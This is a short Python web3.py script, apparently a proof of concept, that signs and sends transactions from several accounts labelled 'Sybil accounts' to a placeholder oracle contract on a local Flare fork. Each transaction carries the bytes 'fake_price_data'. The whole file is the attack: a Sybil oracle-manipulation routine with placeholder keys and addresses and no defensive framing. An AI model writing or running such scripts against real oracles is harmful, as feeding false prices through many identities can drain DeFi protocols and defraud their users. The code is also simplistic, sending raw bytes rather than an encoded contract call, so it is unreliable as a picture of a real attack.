from web3 import Web3

RPC_URL = "http://localhost:8545"  # Local Flare fork
PRIVATE_KEYS = ["PRIVATE_KEY_1", "PRIVATE_KEY_2", "PRIVATE_KEY_3"]  # Sybil accounts
TARGET_ORACLE = "ORACLE_CONTRACT_ADDRESS"

web3 = Web3(Web3.HTTPProvider(RPC_URL))

def submit_fake_data() -> None:
    for key in PRIVATE_KEYS:
        account = web3.eth.account.from_key(key)
        tx = {
            "to": TARGET_ORACLE,
            "value": 0,
            "data": web3.toHex(b"fake_price_data"),
            "gas": 100000,
            "gasPrice": web3.toWei("1", "gwei"),
            "nonce": web3.eth.getTransactionCount(account.address),
        }
        signed_tx = web3.eth.account.sign_transaction(tx, account.key)
        web3.eth.sendRawTransaction(signed_tx.rawTransaction)
        print(f"Sent fake data from {account.address}")

submit_fake_data()